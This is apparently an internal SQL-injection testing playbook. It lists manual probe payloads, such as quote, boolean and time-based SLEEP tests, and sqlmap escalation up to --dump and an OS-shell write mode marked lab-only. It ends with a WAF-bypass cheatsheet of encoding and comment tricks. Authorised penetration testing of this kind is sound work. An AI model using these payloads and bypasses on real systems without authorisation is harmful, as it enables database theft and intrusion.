# SQLi playbook

Always via `scripts/sqlmap-wrap.sh` (read-only by default; raw log in `web-test/raw/`).

## Manual pre-screening (15 seconds per param, before sqlmap)

1. A single quote in the param → error message? different results? The error
   text usually reveals the DBMS.
2. `AND 1=1` vs `AND 1=2` → content difference? (boolean)
3. `AND SLEEP(3)` / `AND pg_sleep(3)` / `AND BENCHMARK(...)` → timing? (blind)
4. `--` / `#` / `;` comment handling reveals the quote context.

## sqlmap escalation

- Start: `-u <url> -p <param>` (level 2 / risk 1 is the wrapper default).
- WAF present: first find the manual payload variant that gets through
  (below), then sqlmap with the matching `-T` tamper script (`between`,
  `randomcase`, `space2comment`).
- POST JSON: `-d '{"id":1}'` (the wrapper passes `-d` through).
- Authenticated: `--cookie '...'` from the creds/ file.
- It's injectable and you want data: `--columns` → `--tables` → `--dump`.
- Write ops (file read/write, OS shell): `SQLMAP_ALLOW_WRITE=1` — lab only,
  say so in the ledger.

## WAF bypass cheatsheet (in order)

`/*!50000union*/` · `/**/` for spaces · mixed case `UNiOn` · double URL-encoding ·
`%0b` / `%a0` for space · inline comments `/*x*/` inside keywords · second-order
injection (stored input re-read later, e.g. after login).
